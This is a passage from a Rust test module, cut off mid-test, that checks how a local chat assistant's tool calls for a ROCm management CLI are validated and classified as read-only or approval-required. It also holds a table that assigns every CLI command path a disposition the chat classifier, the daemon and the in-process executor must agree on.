        let structured = providers::ChatToolCall {
            id: Some("call-missing-prefix".to_owned()),
            name: "install_sdk".to_owned(),
            arguments: serde_json::json!({
                "channel": "release",
                "format": "wheel"
            }),
        };
        let error = validate_chat_tool_call(&structured)
            .unwrap_err()
            .to_string();
        assert!(error.contains("ask the user"), "unexpected error: {error}");

        let command = providers::ChatToolCall {
            id: Some("call-command-missing-prefix".to_owned()),
            name: "rocm_command".to_owned(),
            arguments: serde_json::json!({
                "args": ["install", "sdk", "--channel", "release", "--format", "wheel"],
                "reason": "Install ROCm."
            }),
        };
        let error = validate_chat_tool_call(&command).unwrap_err().to_string();
        assert!(error.contains("ask the user"), "unexpected error: {error}");
    }

    #[test]
    fn chat_tool_call_service_and_watcher_changes_map_to_reviewable_rocm_commands() {
        let stop = providers::ChatToolCall {
            id: Some("call-stop".to_owned()),
            name: "stop_server".to_owned(),
            arguments: serde_json::json!({ "service_id": "svc-qwen" }),
        };
        validate_chat_tool_call(&stop).expect("stop request should validate for review");
        assert_eq!(
            rocm_chat_tool_requested_command(&stop).as_deref(),
            Some("rocm services stop svc-qwen --yes")
        );
        let approval =
            chat_tool_approval_request(&stop, Some("This server is using memory we need."))
                .expect("stop approval should be built");
        assert_eq!(approval.pending_title, "Stop local model server");
        assert_eq!(approval.command_title, "Services");
        assert_eq!(
            approval.args,
            vec![
                "services".to_owned(),
                "stop".to_owned(),
                "svc-qwen".to_owned(),
                "--yes".to_owned(),
            ]
        );
        assert_eq!(
            approval.explanation.as_deref(),
            Some("This server is using memory we need.")
        );

        let enable = providers::ChatToolCall {
            id: Some("call-watch".to_owned()),
            name: "watcher_enable".to_owned(),
            arguments: serde_json::json!({
                "watcher": "server-recover",
                "mode": "propose"
            }),
        };
        validate_chat_tool_call(&enable).expect("watcher enable should validate for review");
        assert_eq!(
            rocm_chat_tool_requested_command(&enable).as_deref(),
            Some("rocm automations enable server-recover --mode propose")
        );
        let approval =
            chat_tool_approval_request(&enable, Some("Recovering failed servers would help."))
                .expect("watcher approval should be built");
        assert_eq!(approval.pending_title, "Enable automation");
        assert_eq!(approval.command_title, "Automations");
        assert_eq!(
            approval.args,
            vec![
                "automations".to_owned(),
                "enable".to_owned(),
                "server-recover".to_owned(),
                "--mode".to_owned(),
                "propose".to_owned(),
            ]
        );

        let disable = providers::ChatToolCall {
            id: Some("call-disable".to_owned()),
            name: "watcher_disable".to_owned(),
            arguments: serde_json::json!({ "watcher": "server-recover" }),
        };
        validate_chat_tool_call(&disable).expect("watcher disable should validate for review");
        assert_eq!(
            rocm_chat_tool_requested_command(&disable).as_deref(),
            Some("rocm automations disable server-recover")
        );
    }

    #[test]
    fn proposal_action_rejects_over_long_proposal_id() {
        let call = providers::ChatToolCall {
            id: None,
            name: "proposal_action".to_owned(),
            arguments: serde_json::json!({
                "proposal_id": "p".repeat(129),
                "action": "show"
            }),
        };
        let err = validate_chat_proposal_action_tool_call(&call)
            .expect_err("over-long proposal_id must be rejected");
        assert!(err.to_string().contains("proposal_id too long"));
    }

    #[test]
    fn chat_tool_call_accepts_expanded_read_only_bridge_tools() {
        for call in [
            providers::ChatToolCall {
                id: None,
                name: "bridge_snapshot".to_owned(),
                arguments: serde_json::json!({}),
            },
            providers::ChatToolCall {
                id: None,
                name: "service_logs".to_owned(),
                arguments: serde_json::json!({
                    "service_id": "svc-qwen",
                    "lines": 120
                }),
            },
            providers::ChatToolCall {
                id: None,
                name: "automations".to_owned(),
                arguments: serde_json::json!({ "event_limit": 12 }),
            },
            providers::ChatToolCall {
                id: None,
                name: "natural_language_plan".to_owned(),
                arguments: serde_json::json!({ "request": "check whether ROCm needs an update" }),
            },
            providers::ChatToolCall {
                id: None,
                name: "port_status".to_owned(),
                arguments: serde_json::json!({ "host": "127.0.0.1", "port": 8188 }),
            },
            providers::ChatToolCall {
                id: None,
                name: "update_check".to_owned(),
                arguments: serde_json::json!({}),
            },
        ] {
            validate_chat_tool_call(&call).expect("read-only bridge tool should validate");
            assert!(
                chat_tool_call_is_read_only(&call),
                "{} should be read-only",
                call.name
            );
        }
    }

    #[test]
    fn chat_tool_call_accepts_assistant_support_command_shapes() {
        for (call, expected_command, read_only) in [
            (
                providers::ChatToolCall {
                    id: None,
                    name: "rocm_command".to_owned(),
                    arguments: serde_json::json!({ "args": ["examine"] }),
                },
                Some("rocm examine"),
                true,
            ),
            (
                providers::ChatToolCall {
                    id: None,
                    name: "gpu_snapshot".to_owned(),
                    arguments: serde_json::json!({}),
                },
                None,
                true,
            ),
            (
                providers::ChatToolCall {
                    id: None,
                    name: "rocm_command".to_owned(),
                    arguments: serde_json::json!({ "args": ["model"] }),
                },
                Some("rocm model"),
                true,
            ),
            (
                providers::ChatToolCall {
                    id: None,
                    name: "install_sdk".to_owned(),
                    arguments: serde_json::json!({
                        "channel": "release",
                        "format": "wheel",
                        "prefix": "D:\\ROCm\\therock_venvs"
                    }),
                },
                Some(
                    "rocm install sdk --channel release --format wheel --approve-replacing-active-default --prefix 'D:\\ROCm\\therock_venvs'",
                ),
                false,
            ),
            (
                providers::ChatToolCall {
                    id: None,
                    name: "rocm_command".to_owned(),
                    arguments: serde_json::json!({ "args": ["comfyui", "install"] }),
                },
                Some("rocm comfyui install --yes"),
                false,
            ),
            (
                providers::ChatToolCall {
                    id: None,
                    name: "launch_server".to_owned(),
                    arguments: serde_json::json!({
                        "model": "qwen",
                        "engine": "vllm",
                        "device": "gpu_required"
                    }),
                },
                Some("rocm serve qwen --managed --engine vllm --device gpu_required"),
                false,
            ),
        ] {
            validate_chat_tool_call(&call).expect("assistant support tool should validate");
            assert_eq!(
                chat_tool_call_is_read_only(&call),
                read_only,
                "{}",
                call.name
            );
            if let Some(expected_command) = expected_command {
                assert_eq!(
                    rocm_chat_tool_requested_command(&call).as_deref(),
                    Some(expected_command)
                );
            }
        }
    }

    #[test]
    fn chat_rocm_command_routes_comfyui_and_engine_actions() {
        let comfy_install = providers::ChatToolCall {
            id: Some("call-comfy".to_owned()),
            name: "rocm_command".to_owned(),
            arguments: serde_json::json!({
                "args": ["comfyui", "install"],
                "reason": "The user asked me to install ComfyUI."
            }),
        };
        validate_chat_tool_call(&comfy_install).expect("ComfyUI install should validate");
        assert!(!chat_tool_call_is_read_only(&comfy_install));
        assert_eq!(
            rocm_chat_tool_requested_command(&comfy_install).as_deref(),
            Some("rocm comfyui install --yes")
        );
        let approval = chat_tool_approval_request(&comfy_install, Some("Install ComfyUI now."))
            .expect("approval should be built");
        assert_eq!(approval.pending_title, "Install ComfyUI");
        assert_eq!(approval.command_title, "ComfyUI");
        assert_eq!(
            approval.args,
            vec![
                "comfyui".to_owned(),
                "install".to_owned(),
                "--yes".to_owned()
            ]
        );

        let lemonade = providers::ChatToolCall {
            id: Some("call-lemonade".to_owned()),
            name: "rocm_command".to_owned(),
            arguments: serde_json::json!({
                "args": ["engines", "install", "lemonade"]
            }),
        };
        validate_chat_tool_call(&lemonade).expect("lemonade engine install should validate");
        assert!(!chat_tool_call_is_read_only(&lemonade));
        assert_eq!(
            rocm_chat_tool_requested_command(&lemonade).as_deref(),
            Some("rocm engines install lemonade")
        );
        let approval =
            chat_tool_approval_request(&lemonade, Some("Install Lemonade for local serving."))
                .expect("approval should be built");
        assert_eq!(approval.pending_title, "Install engine");
        assert_eq!(approval.command_title, "Engine");

        let vllm = providers::ChatToolCall {
            id: Some("call-vllm".to_owned()),
            name: "rocm_command".to_owned(),
            arguments: serde_json::json!({
                "args": ["engines", "install", "vllm"]
            }),
        };
        validate_chat_tool_call(&vllm).expect("vLLM engine install should validate");
        assert!(!chat_tool_call_is_read_only(&vllm));
        assert_eq!(
            rocm_chat_tool_requested_command(&vllm).as_deref(),
            Some("rocm engines install vllm")
        );
        let approval = chat_tool_approval_request(&vllm, Some("Install vLLM for Linux/WSL."))
            .expect("approval should be built");
        assert_eq!(approval.pending_title, "Install engine");
        assert_eq!(approval.command_title, "Engine");

        let comfy_start = providers::ChatToolCall {
            id: Some("call-comfy-start".to_owned()),
            name: "rocm_command".to_owned(),
            arguments: serde_json::json!({
                "args": ["comfyui", "start"]
            }),
        };
        validate_chat_tool_call(&comfy_start).expect("ComfyUI start should validate");
        assert!(!chat_tool_call_is_read_only(&comfy_start));
        let approval = chat_tool_approval_request(&comfy_start, Some("Start ComfyUI locally."))
            .expect("approval should be built");
        assert_eq!(approval.pending_title, "Start ComfyUI");
        assert_eq!(approval.command_title, "ComfyUI");

        let serve = providers::ChatToolCall {
            id: Some("call-serve".to_owned()),
            name: "rocm_command".to_owned(),
            arguments: serde_json::json!({
                "args": ["serve", "qwen", "--engine", "vllm", "--device", "gpu_required", "--managed"]
            }),
        };
        validate_chat_tool_call(&serve).expect("managed serve should validate");
        assert!(!chat_tool_call_is_read_only(&serve));
        assert_eq!(
            rocm_chat_tool_requested_command(&serve).as_deref(),
            Some("rocm serve qwen --engine vllm --device gpu_required --managed")
        );
        let approval = chat_tool_approval_request(&serve, Some("Start the recommended assistant."))
            .expect("approval should be built");
        assert_eq!(approval.pending_title, "Start local model server");
        assert_eq!(approval.command_title, "Serve");

        let vllm_serve = providers::ChatToolCall {
            id: Some("call-vllm-serve".to_owned()),
            name: "rocm_command".to_owned(),
            arguments: serde_json::json!({
                "args": ["serve", "Qwen/Qwen3.5-4B", "--engine", "vllm", "--device", "gpu_required", "--managed"]
            }),
        };
        validate_chat_tool_call(&vllm_serve).expect("managed vLLM serve should validate");
        assert!(!chat_tool_call_is_read_only(&vllm_serve));
        assert_eq!(
            rocm_chat_tool_requested_command(&vllm_serve).as_deref(),
            Some("rocm serve Qwen/Qwen3.5-4B --engine vllm --device gpu_required --managed")
        );

        let config = providers::ChatToolCall {
            id: Some("call-config".to_owned()),
            name: "rocm_command".to_owned(),
            arguments: serde_json::json!({
                "args": ["config", "set-default-engine", "vllm"]
            }),
        };
        validate_chat_tool_call(&config).expect("config change should validate");
        assert!(!chat_tool_call_is_read_only(&config));
        let approval = chat_tool_approval_request(&config, Some("Use vLLM as the default engine."))
            .expect("approval should be built");
        assert_eq!(approval.pending_title, "Change settings");
        assert_eq!(approval.command_title, "Config");
    }

    #[test]
    fn setup_status_is_read_only() {
        for args in [
            vec!["setup".to_owned()],
            vec!["setup".to_owned(), "status".to_owned()],
        ] {
            let action =
                chat_rocm_command_action_from_args(args.clone()).expect("setup status classifies");
            assert!(
                matches!(action, ChatRocmCommandAction::ReadOnly(_)),
                "setup {args:?} should be read-only, got {action:?}"
            );
        }
    }

    #[test]
    fn storage_report_is_read_only_and_removal_requires_approval() {
        for args in [
            vec!["storage".to_owned()],
            vec!["storage".to_owned(), "report".to_owned()],
        ] {
            let action = chat_rocm_command_action_from_args(args.clone())
                .expect("storage report classifies");
            assert!(
                matches!(action, ChatRocmCommandAction::ReadOnly(_)),
                "storage {args:?} only measures folders, so it should be read-only, got {action:?}"
            );
        }

        for verb in ["remove-old-installs", "remove-downloads"] {
            let action =
                chat_rocm_command_action_from_args(vec!["storage".to_owned(), verb.to_owned()])
                    .expect("storage removal classifies");
            match action {
                ChatRocmCommandAction::Approval { args, .. } => {
                    assert!(
                        args.iter().any(|arg| arg == "--yes"),
                        "approved removal runs non-interactively: {args:?}"
                    );
                }
                other @ ChatRocmCommandAction::ReadOnly(_) => {
                    panic!("storage {verb} must require approval, got {other:?}")
                }
            }
        }
    }

    #[test]
    fn setup_reset_requires_approval() {
        let action =
            chat_rocm_command_action_from_args(vec!["setup".to_owned(), "reset".to_owned()])
                .expect("setup reset classifies");
        match action {
            ChatRocmCommandAction::Approval {
                pending_title,
                command_title,
                ..
            } => {
                assert_eq!(pending_title, "Reset first-time setup");
                assert_eq!(command_title, "Setup");
            }
            other @ ChatRocmCommandAction::ReadOnly(_) => {
                panic!("setup reset should require approval, got {other:?}")
            }
        }
    }

    #[test]
    fn proposal_action_show_is_read_only() {
        let call = providers::ChatToolCall {
            id: None,
            name: "proposal_action".to_owned(),
            arguments: serde_json::json!({ "proposal_id": "p1", "action": "show" }),
        };
        validate_chat_tool_call(&call).expect("show validates");
        assert!(
            chat_tool_call_is_read_only(&call),
            "proposal_action show must be read-only"
        );
    }

    #[test]
    fn proposal_action_approve_requires_approval() {
        for action in ["approve", "reject"] {
            let call = providers::ChatToolCall {
                id: None,
                name: "proposal_action".to_owned(),
                arguments: serde_json::json!({ "proposal_id": "p1", "action": action }),
            };
            validate_chat_tool_call(&call).expect("approve/reject validates");
            assert!(
                !chat_tool_call_is_read_only(&call),
                "proposal_action {action} must NOT be read-only"
            );
            let req = chat_tool_approval_request(&call, None).unwrap_or_else(|err| {
                panic!("proposal_action {action} should need approval: {err}")
            });
            assert_eq!(req.command_title, "Reviews");
            assert!(
                req.pending_title.contains("proposal") || req.pending_title.contains("Proposal")
            );
            assert!(
                req.display_command
                    .as_deref()
                    .unwrap_or_default()
                    .contains("p1"),
                "display command should show the proposal id"
            );
        }
    }

    #[test]
    fn proposal_action_rejects_unknown_action() {
        let call = providers::ChatToolCall {
            id: None,
            name: "proposal_action".to_owned(),
            arguments: serde_json::json!({ "proposal_id": "p1", "action": "delete" }),
        };
        assert!(
            validate_chat_tool_call(&call).is_err(),
            "unknown proposal_action `action` must be rejected"
        );
    }

    #[test]
    fn config_set_permissions_classifies_as_approval() {
        // Permission escalation MUST route through approval — the classifier
        // routes every real `config` subcommand to Approval. Verify both modes.
        for mode in ["full_access", "ask"] {
            let action = chat_rocm_command_action_from_args(vec![
                "config".to_owned(),
                "set-permissions".to_owned(),
                mode.to_owned(),
            ])
            .expect("config set-permissions classifies");
            match action {
                ChatRocmCommandAction::Approval { command_title, .. } => {
                    assert_eq!(command_title, "Config");
                }
                other @ ChatRocmCommandAction::ReadOnly(_) => {
                    panic!("config set-permissions {mode} must need approval, got {other:?}")
                }
            }
        }
    }

    #[test]
    fn watcher_validator_rejects_unknown_and_invalid_mode() {
        // Unknown watcher id → rejected.
        let unknown = providers::ChatToolCall {
            id: None,
            name: "watcher_enable".to_owned(),
            arguments: serde_json::json!({ "watcher": "no-such-watcher" }),
        };
        assert!(
            validate_chat_watcher_tool_call(&unknown, true).is_err(),
            "unknown watcher must be rejected"
        );
        // Invalid mode → rejected.
        let bad_mode = providers::ChatToolCall {
            id: None,
            name: "watcher_enable".to_owned(),
            arguments: serde_json::json!({ "watcher": "therock-update", "mode": "rampage" }),
        };
        assert!(
            validate_chat_watcher_tool_call(&bad_mode, true).is_err(),
            "invalid watcher mode must be rejected"
        );
        // Valid watcher + valid mode → accepted.
        let ok = providers::ChatToolCall {
            id: None,
            name: "watcher_enable".to_owned(),
            arguments: serde_json::json!({ "watcher": "therock-update", "mode": "observe" }),
        };
        validate_chat_watcher_tool_call(&ok, true).expect("valid watcher+mode accepted");
        // Disable must reject a `mode`.
        let disable_with_mode = providers::ChatToolCall {
            id: None,
            name: "watcher_disable".to_owned(),
            arguments: serde_json::json!({ "watcher": "therock-update", "mode": "observe" }),
        };
        assert!(
            validate_chat_watcher_tool_call(&disable_with_mode, false).is_err(),
            "disable must reject a mode argument"
        );
    }

    /// What the assistant does with one `rocm` command path, as the places that
    /// decide it must agree: [`chat_rocm_command_action_from_args`] here,
    /// `rocmd`'s `rocm_command` tool, and the chat's in-process executor of
    /// read-only commands (`in_process_read_only_arm` in `mcp_bridge.rs`).
    #[derive(Clone, Copy, Debug)]
    enum Disposition {
        /// Both classifiers say no approval is needed, and the executor has an
        /// arm that runs it.
        ReadOnly,
        /// Both classifiers say no approval is needed, but the executor has no
        /// arm for it, so the executor refuses it as unsupported. The text says
        /// why. This is the one disagreement the table lets stand, and it stays
        /// visible: adding the arm turns the test red until the row says
        /// [`ReadOnly`].
        ReadOnlyWithoutArm(&'static str),
        /// The chat offers it through the approval UI; the daemon's
        /// `rocm_command` refuses it, and the executor has no arm for the bare
        /// command (it has one for the `--dry-run` forms of `install sdk` and
        /// `uninstall`).
        Approval,
        /// `rocm install driver`: the chat runs it without approval only on a host
        /// where installing a driver only reports
        /// ([`crate::driver_plan::host_install_driver_only_reports`]) and asks for
        /// approval elsewhere; the daemon never admits it. The executor's arm is a
        /// dry run on every host and is reached only where the chat says read-only.
        InstallDriver,
        /// Neither classifier offers it and the executor has no arm for it. The
        /// text says why, or says that it is read-only and simply has no arm yet.
        Unavailable(&'static str),
    }
    use Disposition::{Approval, InstallDriver, ReadOnly, ReadOnlyWithoutArm, Unavailable};

    impl Disposition {
        fn label(self) -> String {
            match self {
                ReadOnly => "read-only".to_owned(),
                ReadOnlyWithoutArm(why) => format!("read-only without an arm ({why})"),
                Approval => "approval".to_owned(),
                InstallDriver => "install-driver".to_owned(),
                Unavailable(why) => format!("unavailable ({why})"),
            }
        }
    }

    const NEEDS_A_SUBCOMMAND: &str = "needs a subcommand; the ones offered have their own row";
    const NO_ARM_YET: &str = "read-only, but neither classifier has an arm that admits it yet";
    const WAITS_ON_PEERS: &str =
        "waits on other machines (tailscale, ssh), and an in-process arm takes no deadline";

    /// Every command path of the `rocm` clap tree, space-joined, with what the
    /// assistant does with it. A command added to the tree has no row, which
    /// fails [`every_rocm_command_path_has_an_agreed_assistant_disposition`] until
    /// someone decides: add the arm to both classifiers and to the in-process
    /// executor, with a row here, or an [`Unavailable`] row that says why.
    /// Commands hidden from `--help` are plumbing and need no row; the test
    /// checks that neither classifier nor the executor offers them.
    const ASSISTANT_DISPOSITIONS: &[(&str, Disposition)] = &[
        ("examine", ReadOnly),
        ("diagnose", Unavailable(NO_ARM_YET)),
        (
            "fix",
            Unavailable("applies repairs under its own consent flow"),
        ),
        ("version", ReadOnly),
        ("completions", Unavailable("prints a shell script")),
        ("setup", ReadOnly),
        ("setup status", ReadOnly),
        ("setup reset", Approval),
        ("chat", Unavailable("starts the assistant itself")),
        ("install", Unavailable(NEEDS_A_SUBCOMMAND)),
        ("install sdk", Approval),
        ("install driver", InstallDriver),
        ("update", ReadOnly),
        ("runtimes", ReadOnly),
        ("runtimes list", ReadOnly),
        ("runtimes activate", Approval),
        ("runtimes rollback", Approval),
        ("runtimes uninstall", Approval),
        ("runtimes import", Approval),
        ("runtimes adopt", Approval),
        ("storage", ReadOnly),
        ("storage report", ReadOnly),
        ("storage remove-old-installs", Approval),
        ("storage remove-downloads", Approval),
        ("engines", Unavailable(NEEDS_A_SUBCOMMAND)),
        ("engines list", ReadOnly),
        ("engines install", Approval),
        ("engines shell", Unavailable("opens an interactive shell")),
        ("model", ReadOnly),
        ("serve", Approval),
        ("comfyui", ReadOnly),
        ("comfyui status", ReadOnly),
        ("comfyui models-path", Unavailable(NO_ARM_YET)),
        ("comfyui logs", ReadOnly),
        ("comfyui install", Approval),
        ("comfyui start", Approval),
        ("comfyui stop", Approval),
        ("services", ReadOnly),
        ("services list", ReadOnly),
        ("services logs", ReadOnly),
        ("services stop", Approval),
        ("services restart", Approval),
        (
            "services remove",
            Unavailable("deletes a service's record and log"),
        ),
        ("services prune", Unavailable("deletes service records")),
        ("remote", Unavailable(NEEDS_A_SUBCOMMAND)),
        ("remote targets", ReadOnlyWithoutArm(WAITS_ON_PEERS)),
        ("remote serve", Approval),
        ("remote doctor", Approval),
        ("remote status", ReadOnlyWithoutArm(WAITS_ON_PEERS)),
        ("remote attach", Approval),
        ("remote stop", Approval),
        ("automations", ReadOnly),
        ("automations list", ReadOnly),
        ("automations enable", Approval),
        ("automations disable", Approval),
        ("config", Unavailable(NEEDS_A_SUBCOMMAND)),
        ("config show", ReadOnly),
        ("config set-engine", Approval),
        ("config set-default-engine", Approval),
        ("config clear-default-engine", Approval),
        ("config set-default-runtime", Approval),
        ("config clear-default-runtime", Approval),
        ("config set-telemetry", Approval),
        ("config set-permissions", Approval),
        ("config set-planner-provider", Approval),
        ("config clear-planner-provider", Approval),
        ("config enable-provider", Approval),
        ("config disable-provider", Approval),
        ("config set-provider-key", Approval),
        ("config clear-provider-key", Approval),
        ("logs", ReadOnly),
        ("daemon", ReadOnly),
        ("dash", Unavailable("opens the interactive dashboard")),
        ("bench", Unavailable(NEEDS_A_SUBCOMMAND)),
        ("bench load", Unavailable("saturates a server with load")),
        ("uninstall", Approval),
    ];

    /// Every command path under `command`, as its names (`names[0]` the real
    /// name, the rest aliases) at each level, and whether it is hidden from
    /// `--help` or sits under something that is. clap adds its `help` command
    /// only when it builds the command, so it is skipped in case the tree has
    /// been built.
    fn command_paths(
        command: &clap::Command,
        parents: &mut Vec<Vec<String>>,
        hidden: bool,
        out: &mut Vec<(Vec<Vec<String>>, bool)>,
    ) {
        for subcommand in command.get_subcommands() {
            if subcommand.get_name() == "help" {
                continue;
            }
            let names = std::iter::once(subcommand.get_name())
                .chain(subcommand.get_all_aliases())
                .map(str::to_owned)
                .collect();
            parents.push(names);
            let hidden = hidden || subcommand.is_hide_set();
            out.push((parents.clone(), hidden));
            command_paths(subcommand, parents, hidden, out);
            parents.pop();
        }
    }

    /// Every spelling of a path: each combination of a name and its aliases.
    fn spellings(names: &[Vec<String>]) -> Vec<Vec<String>> {
        names.iter().fold(vec![Vec::new()], |spelled, level| {
            spelled
                .iter()
                .flat_map(|prefix| {
                    level.iter().map(|name| {
                        let mut next = prefix.clone();
                        next.push(name.clone());
                        next
                    })
                })
                .collect()
        })
    }

    /// The argv a classifier is asked about for `path`. A command that refuses or
    /// cannot run the bare path for a reason that has nothing to do with whether
    /// the assistant offers it is given what makes the request well formed.
    fn argv_for(path: &[String]) -> Vec<String> {
        let mut argv = path.to_vec();
        match path.join(" ").as_str() {
            "serve" => argv.extend(["a-model".to_owned(), "--managed".to_owned()]),
            "install sdk" => argv.extend(["--prefix".to_owned(), "/tmp/therock".to_owned()]),
            "services logs" => argv.push("a-service".to_owned()),
            _ => {}
        }
        argv
    }

    /// Both classifiers' answers for `argv`: the chat's action, and whether the
    /// daemon's `rocm_command` runs it without approval.
    fn classifiers_on(argv: &[String]) -> (Result<ChatRocmCommandAction>, bool) {
        (
            chat_rocm_command_action_from_args(argv.to_vec()),
            rocmd::rocm_command_is_read_only(argv),
        )
    }

    /// The point of the table: a command added to `rocm` fails here until it is
    /// classified, and a command path the two classifiers and the executor treat
    /// differently fails here too. Those lists are otherwise hand-written, in two
    /// crates, and a miss in any of them shows up only as a working read-only
    /// command being refused.
    ///
    /// It asks about each command path with the arguments it needs and no flags,
    /// so a read-only form that depends on a flag or on further arguments is not
    /// held to the same answer, and some of them have no arm: `examine --json`,
    /// `runtimes list --json` and `runtimes uninstall <id> --dry-run`, for
    /// example, are read-only in both classifiers and refused as unsupported by
    /// the executor.
    #[test]
    fn every_rocm_command_path_has_an_agreed_assistant_disposition() {
        let cli = <crate::Cli as clap::CommandFactory>::command();
        let mut paths = Vec::new();
        command_paths(&cli, &mut Vec::new(), false, &mut paths);

        let mut problems = Vec::new();
        let canonical = |names: &[Vec<String>]| {
            names
                .iter()
                .map(|level| level[0].as_str())
                .collect::<Vec<_>>()
                .join(" ")
        };

        let table_paths: Vec<&str> = ASSISTANT_DISPOSITIONS
            .iter()
            .map(|(path, _)| *path)
            .collect();
        let tree_paths: Vec<String> = paths
            .iter()
            .filter(|(_, hidden)| !hidden)
            .map(|(names, _)| canonical(names))
            .collect();
        for path in &tree_paths {
            if !table_paths.contains(&path.as_str()) {
                problems.push(format!(
                    "`rocm {path}` is a command with no row in ASSISTANT_DISPOSITIONS: decide \
                     whether the assistant may run it, give each of `chat_rocm_command_action_from_args`, \
                     `rocmd`'s `ensure_rocm_command_is_read_only` and the executor's \
                     `in_process_read_only_arm` an arm for it, and add the row"
                ));
            }
        }
        for path in &table_paths {
            if !tree_paths.iter().any(|tree| tree == path) {
                problems.push(format!(
                    "ASSISTANT_DISPOSITIONS has a row for `rocm {path}`, which is not a visible command"
                ));
            }
        }
        for (index, path) in table_paths.iter().enumerate() {
            if table_paths[..index].contains(path) {
                problems.push(format!("ASSISTANT_DISPOSITIONS lists `rocm {path}` twice"));
            }
        }

        for (names, hidden) in &paths {
            for spelling in spellings(names) {
                let argv = argv_for(&spelling);
                let shown = format!("rocm {}", argv.join(" "));
                let (chat, daemon_read_only) = classifiers_on(&argv);
                if *hidden {
                    if chat.is_ok()
                        || daemon_read_only
                        || crate::chat::in_process_read_only_arm(&argv).is_some()
                    {
                        problems.push(format!(
                            "`{shown}` is hidden from --help but the assistant is offered it"
                        ));
                    }
                    continue;
                }
                let Some((_, disposition)) = ASSISTANT_DISPOSITIONS
                    .iter()
                    .find(|(path, _)| *path == canonical(names))
                else {
                    continue;
                };
                let chat_says = match &chat {
                    Ok(ChatRocmCommandAction::ReadOnly(_)) => "runs it without approval",
                    Ok(ChatRocmCommandAction::Approval { .. }) => "offers it for approval",
                    Err(_) => "refuses it",
                };
                let daemon_says = if daemon_read_only {
                    "runs it without approval"
                } else {
                    "refuses it"
                };
                let agrees = match disposition {
                    ReadOnly | ReadOnlyWithoutArm(_) => {
                        matches!(chat, Ok(ChatRocmCommandAction::ReadOnly(_))) && daemon_read_only
                    }
                    Approval => {
                        matches!(chat, Ok(ChatRocmCommandAction::Approval { .. }))
                            && !daemon_read_only
                    }
                    InstallDriver => {
                        !daemon_read_only
                            && if crate::driver_plan::host_install_driver_only_reports() {
                                matches!(chat, Ok(ChatRocmCommandAction::ReadOnly(_)))
                            } else {
                                matches!(chat, Ok(ChatRocmCommandAction::Approval { .. }))
                            }
                    }
                    Unavailable(_) => chat.is_err() && !daemon_read_only,
                };
                if !agrees {
                    problems.push(format!(
                        "`{shown}` is {} in ASSISTANT_DISPOSITIONS, but the chat \
                         {chat_says} and the daemon {daemon_says}",
                        disposition.label()
                    ));
                }

                // The `rocm_command` tool hands the executor only what the chat
                // classified read-only (`run_internal_mcp_call`'s `rocm_command`
                // arm in `mcp_bridge.rs`), so it is asked about the argv the chat
                // would hand it. An arm for a command the chat does not call
                // read-only is unreachable through that tool today and would run
                // without approval once a classifier admitted that command.
                let executor_has_arm = match &chat {
                    Ok(ChatRocmCommandAction::ReadOnly(args)) => {
                        crate::chat::in_process_read_only_arm(args).is_some()
                    }
                    _ => crate::chat::in_process_read_only_arm(&argv).is_some(),
                };
                if executor_has_arm != matches!(disposition, ReadOnly | InstallDriver) {
                    problems.push(format!(
                        "`{shown}` is {} in ASSISTANT_DISPOSITIONS, but the in-process \
                         executor `in_process_read_only_arm` {} for it",
                        disposition.label(),
                        if executor_has_arm {
                            "has an arm"
                        } else {
                            "has no arm"
                        }
                    ));
                }
            }
        }

        assert!(problems.is_empty(), "\n{}", problems.join("\n"));
    }

    /// `rocm config`, `runtimes` and `storage` take a subcommand, so a call whose
    /// second word is not one, in the spelling the call runs with, fails in clap
    /// after approval. The table test above asks only about the real paths, so
    /// the unknown words are held here, with the refusal that names the
    /// subcommands the model may use instead.
    #[test]
    fn approval_is_offered_only_for_a_real_subcommand() {
        use crate::test_support::owned_argv;
        for (argv, offered) in [
            (vec!["config"], "show"),
            (vec!["config", "bogus"], "show"),
            (vec!["config", "--json"], "show"),
            (vec!["config", "SET-TELEMETRY", "off"], "set-telemetry"),
            (vec!["runtimes", "bogus"], "activate"),
            (vec!["storage", "bogus"], "remove-downloads"),
        ] {
            let error = chat_rocm_command_action_from_args(owned_argv(&argv))
                .expect_err(&format!("`rocm {}` fails in clap", argv.join(" ")))
                .to_string();
            assert!(
                error.contains("needs one of its subcommands") && error.contains(offered),
                "`rocm {}` is refused with the subcommands it has, got: {error}",
                argv.join(" ")
            );
            assert!(
                !error.contains("bogus"),
                "the model's own word is not echoed: {error}"
            );
        }
        for (argv, title) in [
            (vec!["config", "set-telemetry", "off"], "Config"),
            (vec!["runtimes", "activate", "a-runtime"], "Runtimes"),
            (vec!["storage", "remove-downloads"], "Storage"),
        ] {
            match chat_rocm_command_action_from_args(owned_argv(&argv)) {
                Ok(ChatRocmCommandAction::Approval { command_title, .. }) => {
                    assert_eq!(command_title, title);
                }
                other => panic!(
                    "`rocm {}` is offered for approval: {other:?}",
                    argv.join(" ")
                ),
            }
        }
        assert!(matches!(
            chat_rocm_command_action_from_args(owned_argv(&["config", "show"])),
            Ok(ChatRocmCommandAction::ReadOnly(_))
        ));
    }

    #[test]
    fn lifecycle_read_mutate_split_is_honest() {
        let read_only = [
            vec!["update".to_owned()],
            vec!["comfyui".to_owned(), "status".to_owned()],
            vec!["comfyui".to_owned(), "logs".to_owned()],
            vec!["uninstall".to_owned(), "--dry-run".to_owned()],
            vec!["setup".to_owned(), "status".to_owned()],
            vec![
                "runtimes".to_owned(),
                "uninstall".to_owned(),
                "old-runtime".to_owned(),
                "--dry-run".to_owned(),
            ],
            vec![
                "runtimes".to_owned(),
                "remove".to_owned(),
                "old-runtime".to_owned(),
                "--dry-run".to_owned(),
            ],
            // Must agree with the daemon's `ensure_rocm_command_is_read_only`;
            // `every_rocm_command_path_has_an_agreed_assistant_disposition`
            // holds every command path to that, flags aside.
            vec!["remote".to_owned(), "targets".to_owned()],
            vec!["remote".to_owned(), "status".to_owned()],
        ];
        for args in read_only {
            let action = chat_rocm_command_action_from_args(args.clone())
                .unwrap_or_else(|err| panic!("{args:?} should classify: {err}"));
            assert!(
                matches!(action, ChatRocmCommandAction::ReadOnly(_)),
                "{args:?} should be read-only, got {action:?}"
            );
        }

        // Paired with whether the command has a `--yes` to inject. The flag
        // exists to keep a consent prompt from hanging a null-stdin spawn, so
        // the demand only makes sense for commands that would prompt — and
        // injecting it where clap defines no such flag would make the spawn fail
        // to parse rather than succeed unattended.
        let mutating = [
            (vec!["update".to_owned(), "--apply".to_owned()], true),
            // These start, publish or tear down on another machine. They take no
            // `--yes` because they never prompt: consent is the approval step
            // itself, and every destructive choice they make is already settled
            // by an explicit flag (`remote stop --force`). Give any of them an
            // interactive prompt and it needs a consent flag here too.
            (
                vec![
                    "remote".to_owned(),
                    "serve".to_owned(),
